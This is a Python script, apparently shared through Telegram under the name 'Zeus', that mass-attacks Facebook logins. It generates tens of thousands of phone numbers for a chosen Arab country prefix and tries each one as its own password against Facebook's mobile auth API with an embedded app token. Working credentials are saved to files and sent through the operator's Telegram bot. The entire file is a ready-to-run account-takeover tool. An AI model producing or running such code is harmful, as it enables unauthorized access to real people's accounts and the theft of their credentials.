#احبك
import subprocess
import sys
def _():
 ___ = ['requests']
 for __ in ___:
  try:
   __import__(__)
  except:
   subprocess.check_call([sys.executable, '-m', 'pip', 'install', __], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
_()
import os, sys, requests, random, json, time, uuid, webbrowser
from concurrent.futures import ThreadPoolExecutor as r
from datetime import datetime

# ═══════════════════════════════════════════════════
# 🎨 الألوان
# ═══════════════════════════════════════════════════
P = "\x1b[38;5;129m"       # بنفسجي (Purple)
R = "\x1b[1;91m"           # أحمر (Red)
W = "\x1b[1;37m"           # أبيض (White)
Y = "\x1b[1;93m"           # أصفر
DY = "\x1b[38;5;220m"      # أصفر غامض (Dark Yellow)
G = '\x1b[1;32m'           # أخضر
B = "\033[1;96m"           # أزرق فاتح (لأكواد الدول)
RESET = "\x1b[0m"

version = "2.0"
__date__ = datetime.now().strftime("%Y-%m-%d")

xlinex = f"{P}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{RESET}"
xpxx = f"{R}>>>{RESET} "
xp = f"{R}<[{P}●{R}]>{RESET} "

# ═══════════════════════════════════════════════════
# 📱 الاتصال الجديد (User-Agent)
# ═══════════════════════════════════════════════════
NEW_UA = 'Dalvik/2.1.0 (Linux; U; Android 13; RMX3081 Build/RKQ1.211119.001) [FBAN/ViewpointsForAndroid;FBAV/286.0.0.1.109;FBBV/768956344;FBRV/0;FBPN/com.facebook.viewpoints;FBLC/ar_AR;FBMF/realme;FBBD/realme;FBDV/RMX3081;FBSV/13;FBCA/arm64-v8a:armeabi-v7a:armeabi;FBDM/{density=3.0,width=1080,height=2242};FB_FW/1;]'

id = []
ok, loop, cp = 0, 0, 0

# ═══════════════════════════════════════════════════
# 📊 شاشة التحميل
# ═══════════════════════════════════════════════════
def show_loading_screen():
    # 1. اللوكو البنفسجي
    logo_art = [
        f"{P}●─────━Zeus─────━●",
        f"{R}╱╱╭━━━┳━┳━━━┳━╮",
        f"{P}╭━┫╭━╮┃━┫╭━╮┃━┫",
        f"{R}┃╋┣╯╭╯┣━┣╯╭╯┣━┃",
        f"{P}┃╭╯╱┃╭┻━╯╱┃╭┻━╯",
        f"{R}╰╯╱╱┃┃╱╱╱╱┃┃"
    ]
    
    for line in logo_art:
        print(line)
        time.sleep(0.05)
        
    print()
    
    # 2. الخط اللي فوق النص الصيني
    print(f"{R}  ×─> {R}━━━━━{P}━━━━━{Y}━━━━━━━━━{R}━━━━━━━ <-{RESET}")
    
    # 3. النص الصيني (الكوري) باللون الأصفر الغامض
    korean_text = [
        "ㅂㅈ둎ㄴ묘ㅑㅏㅍㅌㄷㄴ퍼ㅑㅕㅐ멋넛냣아ㅛ아요ㅏㅛ",
        "아ㅛ잏틒ㅋㄹ닛뎌내ㅛㅑㅅ냣내ㅛㅇ",
        "ㄷ벼냣냣냣낳타핰효오로러처러ㅕ려려려러ㅓ퍼처러",
        "추하허ㅗ러러ㅓ처류",
        "ㅛㄱㅈㄴ포ㅑㅅㅈㅂ뎌ㅐㅐㅏㅠㅌㄴㅈ"
    ]
    
    for text in korean_text:
        print(f"{DY}{text}{RESET}")
        
    # 4. الخط اللي تحت النص الصيني
    print(f"{R}  ×─> {R}━━━━━━━{P}━━━━━━{Y}━━━━━━━━━━━{R}━━━━━━━━ <-{RESET}")
    
    # 5. الخط البنفسجي الطويل
    print(f"{P}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━{RESET}\n")
    time.sleep(1)

# ═══════════════════════════════════════════════════
# 📊 الحقوق
# ═══════════════════════════════════════════════════
def print_rights():
    print(f"""{xlinex}
{R}  DEVELOPER {R}>>> {W}Zeus-{RESET}
{R}  STATUS    {R}>>> {W}Premium{RESET}
{R}  VERSION   {R}>>> {W}V/{G}2.0{RESET}
{xlinex}
{P}  DEV Zeus | @R7_36 + R7Aih1{RESET}
{xlinex}
{R}  <[{P}●{R}]> {R}FUTURES  {R}>>> {W}FILE{R}〤{W}CLONE{RESET}
{R}  <[{P}●{R}]> {R}DEV      {R}>>> {W}Zeus ~ @R7_36 +{RESET}
{R}  <[{P}●{R}]> {R}trust    {R}>>> {W}t.me/R7Aih1{RESET}
{xlinex}""")

# ═══════════════════════════════════════════════════
# 🌍 قائمة الدول العربية (28 دولة)
# ═══════════════════════════════════════════════════
countries_data = {
    "1": {"name": "Iraq", "codes": ["0750", "0770", "0780"]},
    "2": {"name": "Saudi Arabia", "codes": ["050", "053", "054", "055", "056", "058"]},
    "3": {"name": "Egypt", "codes": ["010", "011", "012", "015", "016", "017"]},
    "4": {"name": "UAE", "codes": ["050", "052", "054", "055", "056", "058"]},
    "5": {"name": "Kuwait", "codes": ["500", "503", "505", "506", "507", "509"]},
    "6": {"name": "Qatar", "codes": ["330", "331", "332", "333", "334", "335"]},
    "7": {"name": "Bahrain", "codes": ["310", "311", "312", "313", "314", "315"]},
    "8": {"name": "Oman", "codes": ["710", "712", "714", "715", "716", "718"]},
    "9": {"name": "Yemen", "codes": ["700", "701", "702", "703", "704", "705"]},
    "10": {"name": "Jordan", "codes": ["070", "071", "072", "077", "078", "079"]},
    "11": {"name": "Syria", "codes": ["090", "091", "092", "093", "094", "095"]},
    "12": {"name": "Lebanon", "codes": ["030", "031", "032", "033", "034", "035"]},
    "13": {"name": "Palestine", "codes": ["050", "051", "052", "053", "054", "055"]},
    "14": {"name": "Libya", "codes": ["910", "911", "912", "913", "914", "915"]},
    "15": {"name": "Tunisia", "codes": ["200", "201", "202", "203", "204", "205"]},
    "16": {"name": "Algeria", "codes": ["055", "056", "066", "067", "077", "079"]},
    "17": {"name": "Morocco", "codes": ["600", "601", "602", "603", "604", "605"]},
    "18": {"name": "Mauritania", "codes": ["410", "411", "412", "413", "414", "415"]},
    "19": {"name": "Sudan", "codes": ["090", "091", "092", "093", "094", "095"]},
    "20": {"name": "Somalia", "codes": ["060", "061", "062", "063", "064", "065"]},
    "21": {"name": "Djibouti", "codes": ["770", "771", "772", "773", "774", "775"]},
    "22": {"name": "Comoros", "codes": ["320", "321", "322", "323", "324", "325"]},
    "23": {"name": "Turkey", "codes": ["530", "532", "555"]},
    "24": {"name": "Iran", "codes": ["910", "912", "915"]},
    "25": {"name": "Chad", "codes": ["235", "236"]},
    "26": {"name": "South Sudan", "codes": ["211", "212"]},
    "27": {"name": "Eritrea", "codes": ["291", "292"]},
    "28": {"name": "Cyprus", "codes": ["991", "992", "995"]}
}

# ═══════════════════════════════════════════════════
# 🚀 القائمة الرئيسية
# ═══════════════════════════════════════════════════
def menu():
    global token, idas
    os.system('clear')
    
    # ✅ هنا التعديل: فتح رابط القناة أول ما تشتغل الأداة
    webbrowser.open('https://t.me/R7Aih1')
    
    show_loading_screen()
    print_rights()
    
    print(f"\n{xlinex}")
    token = input(f"{xp}{W}TOKEN {R}>>> {RESET}")
    
    print() 
    idas = input(f"{xp}{W}ID {R}>>> {RESET}")
    print(f"{xlinex}")
    
    os.system('clear')
    show_loading_screen()
    print_rights()
    
    for k, v in countries_data.items():
        codes_str = f" {R}|{RESET} ".join([f"{B}{c}{RESET}" for c in v["codes"]])
        print(f"{R}[{k}] {R}{v['name']} {R}➔ {codes_str}{RESET}")
        
    print(f"\n{R}═══════════════════════════════════════════════════════{RESET}")
    
    country_choice = input(f"\n{xp}{W}Select the country number (1-28) {R}>>> {RESET}").strip()
    
    if country_choice not in countries_data:
        print(f"{R}Invalid choice!{RESET}")
        sys.exit()
        
    sim = random.choice(countries_data[country_choice]["codes"])
    
    chosen_codes = " | ".join(countries_data[country_choice]["codes"])
    print(f"\n{B}[+] Country Selected: {R}{countries_data[country_choice]['name']}")
    print(f"{B}[+] Codes: {chosen_codes}{RESET}")
    time.sleep(1.5)
    
    generated = set()
    while len(generated) < 99999:
        nmp = "".join(random.choice('1234509876') for ing in range(7))
        if nmp not in generated:
            generated.add(nmp)
            id.append(nmp)
            
    with r(max_workers=30) as am:
        os.system('clear')
        print("\033[H\033[J", end="") 
        show_loading_screen()
        print_rights()
        print(f"\n{R}═══════════════════════════════════════════════════════{RESET}\n")
        
        for idx in id:
            ids = sim + str(idx)
            pwxs = [ids]
            am.submit(crackfree, ids, pwxs)
            
    print('')
    print('\033[1;37m\033[1m-'*45)
    exit()

def crackfree(ids, pwxs):
    global ok, loop, cp
    sys.stdout.write(f'\r {xp} {W}<[Zeus-{loop}]>{Y}[CP-{cp}] {G}<[OK-{ok}]> {RESET}')
    sys.stdout.flush()
    
    for pw in pwxs:
        try:
            headers = {
                "User-Agent": NEW_UA,
                "Accept-Encoding": "gzip, deflate",
                "x-fb-connection-quality": "EXCELLENT",
                "x-fb-friendly-name": "authenticate",
                "x-fb-http-engine": "Liger",
                "x-fb-client-ip": "True",
                "x-fb-server-cluster": "True",
                "authorization": "OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32",
            }
            data = pm(ids, pw)
            
            req = requests.post('https://b-graph.facebook.com/auth/login', headers=headers, data=data, timeout=10).json()      
            
            if 'session_key' in req:
                ok += 1
                print(f'\r\r{G}[OK] {ids} | {pw}{RESET}                          ')
                open('/storage/emulated/0/OK_Zeus.txt', 'a').write(f'{ids}|{pw}\n')
                
                tele(f"""OK✅


❖ - 𝐔𝐒𝐄𝐑𝐍𝐀𝐌 : {ids}
❖ - 𝐏𝐀𝐒𝐒𝐖𝐑𝐃 : {pw}

tg://openmessage?user_id={idas}
ـــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــ
DEV :: @R7_36 + Zeus
 trust » https://t.me/R7Aih1""")
                break
            elif 'www.facebook.com' in req["error"]["message"]:
                cp += 1
                print(f'\r\r{G}[CP] {ids} | {pw}{RESET}                          ')
                open('/storage/emulated/0/CP_Zeus.txt', 'a').write(f'{ids}|{pw}\n')
                
                tele(f"""CP ❌


❖ - 𝐔𝐒𝐄𝐑𝐍𝐀𝐌 : {ids}
❖ - 𝐏𝐀𝐒𝐒𝐖𝐑𝐃 : {pw}

tg://openmessage?user_id={idas}
ـــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــــ
DEV :: @R7_36 + Zeus
 trust » https://t.me/R7Aih1""")
                break
            else:
                pass
        except requests.exceptions.ConnectionError:
            time.sleep(1)
            pass
    loop += 1

def pm(email_or_phone, password):
    device_id = str(uuid.uuid4())
    family_device_id = str(uuid.uuid4())
    secure_family_device_id = str(uuid.uuid4())
    adid = str(uuid.uuid4())
    current_timestamp = int(time.time())
    pwd_enc = f"#PWD_FB4A:0:{current_timestamp}:{password}"
    payload = {
        "adid": adid,
        "format": "json",
        "device_id": device_id,
        "email": email_or_phone,
        "password": pwd_enc,
        "generate_analytics_claim": "1",
        "community_id": "",
        "cpl": "true",
        "try_num": "1",
        "family_device_id": family_device_id,
        "secure_family_device_id": secure_family_device_id,
        "credentials_type": "password",
        "generate_session_cookies": "1",
        "error_detail_type": "button_with_disabled",
        "source": "login",
        "generate_machine_id": "1",
        "currently_logged_in_userid": "0",
        "locale": "ar_AR",
        "client_country_code": "EG",
        "fb_api_req_friendly_name": "authenticate",
        "fb_api_caller_class": "Fb4aAuthHandler",
        "api_key": "882a8490361da98702bfa97a021ddc14d",
        "access_token": "350685531728|62f8ce9f74b12f84c123cc23437a4a32",
    }
    return payload

def tele(msg):
    try:
        requests.post(f"https://api.telegram.org/bot{token}/sendMessage", data={"chat_id": idas, "text": msg})
    except:
        pass

if __name__ == "__main__":
    menu()
